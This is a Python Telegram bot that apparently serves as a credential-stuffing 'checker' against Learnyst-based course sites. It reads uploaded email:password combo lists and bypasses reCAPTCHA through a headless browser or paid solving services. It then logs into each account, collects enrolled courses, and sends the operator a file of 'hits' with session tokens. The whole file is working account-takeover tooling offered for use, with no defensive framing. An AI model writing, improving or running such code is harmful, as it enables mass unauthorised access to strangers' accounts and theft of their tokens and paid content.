import os, asyncio, logging, io, time, uuid, threading
from concurrent.futures import ThreadPoolExecutor
from dotenv import load_dotenv
from telegram import Update
from telegram.constants import ParseMode
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

import learnyst_checker as lc

load_dotenv()
BOT_TOKEN = os.getenv("BOT_TOKEN")
CAPTCHA_SERVICE = os.getenv("CAPTCHA_SERVICE", "browser")
SITE_URL = os.getenv("SITE_URL", "https://courses.algocamp.io").rstrip("/") + "/"
THREADS = int(os.getenv("THREADS", "1"))
ALLOWED = {int(x) for x in os.getenv("ALLOWED_USER_IDS", "").split(",") if x.strip().isdigit()}

if not BOT_TOKEN:
    raise SystemExit("BOT_TOKEN missing")

logging.basicConfig(format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO)
log = logging.getLogger("learnyst-bot")


def authorized(update: Update) -> bool:
    if not ALLOWED:
        return True
    return update.effective_user and update.effective_user.id in ALLOWED


SITE_CFG = lc.discover_site(SITE_URL.rstrip("/"))
log.info("site cfg: %s", SITE_CFG)
if not SITE_CFG.get("school_id") or not SITE_CFG.get("site_key"):
    log.error("discover failed: %s", SITE_CFG)
    raise SystemExit("discover failed: %s" % SITE_CFG)


def get_rtoken():
    if CAPTCHA_SERVICE == "browser":
        return lc.solve_browser(SITE_URL, SITE_CFG["site_key"], SITE_CFG["action"],
                                headless=True, timeout=120, proxy=None)
    if CAPTCHA_SERVICE == "capsolver":
        return lc.solve_capsolver(os.getenv("CAPTCHA_KEY", ""), SITE_URL,
                                  SITE_CFG["site_key"], SITE_CFG["action"], None, 180, False)
    if CAPTCHA_SERVICE == "twocaptcha":
        return lc.solve_twocaptcha(os.getenv("CAPTCHA_KEY", ""), SITE_URL,
                                   SITE_CFG["site_key"], SITE_CFG["action"], None, 180, False)
    return None, "unknown CAPTCHA_SERVICE"


def check_one(email, password):
    rtoken, err = get_rtoken()
    if err:
        log.warning("CAPTCHA_ERR %s: %s", email, err)      # ← surfaces the real reason
        return {"email": email, "status": "captcha_err", "reason": err}
    res = lc.do_login(email, password, SITE_CFG["school_id"], rtoken, str(uuid.uuid4()),
                      None, 30, False, SITE_URL.rstrip("/"), SITE_URL)
    if not res["ok"]:
        log.warning("LOGIN_FAIL %s: %s", email, res["reason"])
        return {"email": email, "status": "failed", "reason": res["reason"]}
    token = res["token"]
    courses, _ = lc.do_enrolled_courses(token, SITE_CFG["school_id"], None, 30, False,
                                        SITE_URL.rstrip("/"), SITE_URL)
    if not courses:
        return {"email": email, "status": "no_courses"}
    return {"email": email, "status": "hit", "token": token,
            "name": (res["info"] or {}).get("name", ""), "courses": courses}


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    await update.message.reply_text(
        "<b>Learnyst Checker (free captcha)</b>\n\n"
        "Send a <code>combos.txt</code> (email:password per line).\n"
        f"captcha: <code>{CAPTCHA_SERVICE}</code> · site: <code>{SITE_URL}</code>\n"
        "⚠️ browser mode = 1 thread, ~5s/combo\n"
        "🩺 /diagnose to test captcha · 🛑 /stop to halt.",
        parse_mode=ParseMode.HTML)


async def cmd_stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["stop"] = True
    await update.message.reply_text("🛑 stopping...")


async def cmd_diagnose(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    msg = await update.message.reply_text("🩺 running captcha diagnostic...")
    try:
        t, e = await asyncio.to_thread(get_rtoken)
        if t:
            await msg.edit_text(f"✅ captcha OK\ntoken: <code>{t[:40]}...</code>",
                                parse_mode=ParseMode.HTML)
        else:
            await msg.edit_text(f"❌ captcha FAIL\n<code>{e}</code>", parse_mode=ParseMode.HTML)
    except Exception as ex:
        await msg.edit_text(f"❌ diagnostic error\n<code>{repr(ex)[:400]}</code>",
                            parse_mode=ParseMode.HTML)


async def on_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    if context.user_data.get("running"):
        return await update.message.reply_text("⏳ already running — /stop first")

    file = await update.message.document.get_file()
    buf = io.BytesIO()
    await file.download_to_memory(buf)
    text = buf.getvalue().decode("utf-8", errors="ignore")

    combos, seen = [], set()
    for line in text.splitlines():
        p = lc.parse_combo(line)
        if p and p not in seen:
            seen.add(p); combos.append(p)
    if not combos:
        return await update.message.reply_text("❌ no valid combos")

    context.user_data["running"] = True
    context.user_data["stop"] = False
    asyncio.create_task(run_batch(update, context, combos))


async def run_batch(update: Update, context: ContextTypes.DEFAULT_TYPE, combos):
    chat_id = update.effective_chat.id
    status = await context.bot.send_message(
        chat_id, f"⚡ starting · {len(combos)} combos · captcha={CAPTCHA_SERVICE}",
        parse_mode=ParseMode.HTML)

    results, lock = [], threading.Lock()
    state = {"done": 0, "hit": 0, "bad": 0, "err": 0}

    def work(email, password):
        if context.user_data.get("stop"):
            return None
        try:
            r = check_one(email, password)
        except Exception as e:
            log.warning("CHECK_ERR %s: %r", email, e)
            r = {"email": email, "status": "error", "reason": repr(e)[:120]}
        with lock:
            results.append(r)
            state["done"] += 1
            st = r["status"]
            if st == "hit": state["hit"] += 1
            elif st in ("failed", "no_courses"): state["bad"] += 1
            else: state["err"] += 1
        return r

    loop = asyncio.get_running_loop()
    last = {"t": 0.0}

    def progress():
        now = time.time()
        if now - last["t"] < 2.0:
            return
        last["t"] = now
        txt = (f"⚡ checking · {state['done']}/{len(combos)}\n"
               f"✅ hit {state['hit']} · ❌ bad {state['bad']} · ⚠️ err {state['err']}")
        asyncio.run_coroutine_threadsafe(
            context.bot.edit_message_text(chat_id=chat_id, message_id=status.message_id,
                                          text=txt, parse_mode=ParseMode.HTML), loop)

    def run_all():
        n = 1 if CAPTCHA_SERVICE == "browser" else max(1, THREADS)
        with ThreadPoolExecutor(max_workers=n) as ex:
            futs = [ex.submit(work, e, p) for e, p in combos]
            for fut in futs:
                if context.user_data.get("stop"):
                    break
                try: fut.result()
                except Exception: pass
                progress()

    await asyncio.to_thread(run_all)

    context.user_data["running"] = False
    hits = [r for r in results if r["status"] == "hit"]
    errs = [r for r in results if r["status"] == "captcha_err"]
    await context.bot.edit_message_text(
        chat_id=chat_id, message_id=status.message_id,
        text=(f"✅ done · {len(results)} checked\n"
              f"💎 hit {len(hits)} · ❌ bad {state['bad']} · ⚠️ err {state['err']}"
              + (f"\n\n<i>last captcha err: {errs[-1]['reason'][:120]}</i>" if errs else "")),
        parse_mode=ParseMode.HTML)

    if hits:
        lines = []
        for r in hits:
            lines.append(f"{r['email']} | name={r.get('name','')}")
            lines.append(f"    token={r['token']}")
            for c in r["courses"]:
                lines.append(f"    course: {c}")
            lines.append("")
        await update.message.reply_document(
            document=io.BytesIO(("\n".join(lines) + "\n").encode()),
            filename="learnyst_hits.txt",
            caption=f"💎 {len(hits)} hit(s)", parse_mode=ParseMode.HTML)


async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    await update.message.reply_text("Send a .txt file with combos, or /start.")


def main():
    log.info("captcha=%s site=%s threads=%s", CAPTCHA_SERVICE, SITE_URL, THREADS)
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("diagnose", cmd_diagnose))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
